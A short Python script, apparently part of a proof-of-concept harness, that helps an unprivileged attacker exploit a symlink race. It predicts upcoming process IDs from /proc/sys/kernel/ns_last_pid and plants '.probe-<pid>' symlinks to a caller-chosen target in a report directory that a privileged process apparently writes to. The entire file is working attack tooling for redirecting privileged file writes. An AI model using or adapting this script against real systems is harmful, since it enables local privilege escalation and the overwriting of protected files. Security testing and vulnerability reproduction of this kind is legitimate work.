#!/usr/bin/env python3
"""Plant .probe-<pid> symlinks in an attacker-owned report directory.

Run as the unprivileged attacker. The target path is supplied by the caller.
This only creates inert symlinks; it does not open or modify the target.
"""
import os
import sys

def main() -> int:
    if len(sys.argv) != 5:
        print("usage: plant_probes.py <target> <dir> <count> <fallback_start>")
        return 2
    target, directory, count_s, fallback_s = sys.argv[1:5]
    count = int(count_s)
    fallback = int(fallback_s)
    source = "attacker-readable-ns_last_pid"
    try:
        with open("/proc/sys/kernel/ns_last_pid", "r", encoding="ascii") as f:
            last = int(f.read().strip())
    except Exception as exc:
        source = f"fallback-root-provided ({type(exc).__name__})"
        last = fallback - 1
    start = last + 1
    end = start + count - 1
    for pid in range(start, end + 1):
        os.symlink(target, os.path.join(directory, f".probe-{pid}"))
    print(f"PLANT_SOURCE={source}")
    print(f"PLANT_TARGET={target}")
    print(f"PLANT_DIR={directory}")
    print(f"PLANT_START={start}")
    print(f"PLANT_END={end}")
    print(f"PLANT_COUNT={count}")
    return 0

if __name__ == "__main__":
    raise SystemExit(main())
